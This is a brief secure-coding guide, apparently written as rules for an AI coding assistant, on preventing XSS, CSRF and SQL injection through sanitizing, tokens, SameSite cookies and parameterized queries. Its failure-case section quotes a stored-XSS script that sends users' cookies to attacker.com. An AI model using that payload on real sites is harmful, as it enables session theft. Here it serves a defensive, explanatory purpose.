# The Big Three: CSRF, XSS & SQL Injection Prevention

## Purpose
To provide definitive protection strategies against the most common and damaging web vulnerabilities, ensuring the application remains resilient against automated and targeted attacks.

## 1. XSS (Cross-Site Scripting)
**Goal**: Prevent attackers from injecting malicious scripts into the UI.
- **Strategy**: **Sanitize on Render, Validate on Input.**
- **Action**: Use `DOMPurify` for any raw HTML rendering.
- **Action**: Use modern frameworks (React/Vue) that escape data by default.
- **Action**: Implement a strict **Content Security Policy (CSP)**.

## 2. CSRF (Cross-Site Request Forgery)
**Goal**: Prevent attackers from making requests on behalf of an authenticated user.
- **Strategy**: **Secret Tokens or SameSite Cookies.**
- **Action**: Set cookies with `SameSite=Lax` or `Strict`.
- **Action**: Use a `csrf-token` header for non-GET requests if not using SameSite cookies.
- **Action**: Verify the `Origin` and `Referer` headers for sensitive actions.

## 3. SQL Injection
**Goal**: Prevent attackers from manipulating database queries.
- **Strategy**: **Parameterized Queries / ORMs.**
- **Action**: Never use string interpolation (`${user_id}`) in queries.
- **Action**: Use an ORM like **Prisma** or **TypeORM** which handles escaping automatically.
- **Action**: If using raw SQL, use prepared statements: `db.query('SELECT * FROM users WHERE id = $1', [id])`.

## Recommended Practices
- **Input Sanitization**: Strip HTML tags from strings that shouldn't have them.
- **Security Headers**: Use `helmet` to set secure HTTP headers automatically.
- **WAF (Web Application Firewall)**: Use Cloudflare or AWS WAF to block common attack patterns before they reach the server.

## Common Mistakes
- **Trusting Internal Data**: Assuming data from your own DB is safe (it might have been injected earlier).
- **Incomplete CSRF protection**: Only protecting POST but forgetting DELETE/PATCH.
- **Lazy Sanitization**: Using a regex instead of a proven library like `DOMPurify`.

## AI Assistant Instructions
- Automatically flag any string interpolation in SQL queries.
- Suggest `helmet` for every backend project.
- When generating forms, remind users to check for CSRF protection.

## Real-World Failure Cases
- **Failure**: A user posts a comment `<script>fetch('http://attacker.com?cookie=' + document.cookie)</script>`. Every user who views the comment has their session stolen.
- **Fix**: Sanitize all user-generated content before rendering.

## Best Practices Checklist
- [ ] No raw SQL interpolation?
- [ ] SameSite cookies configured?
- [ ] CSP headers active?

## Final Validation Checklist
- [ ] Is the app resilient to the OWASP ZAP scan?
- [ ] Are all inputs validated against a strict schema?
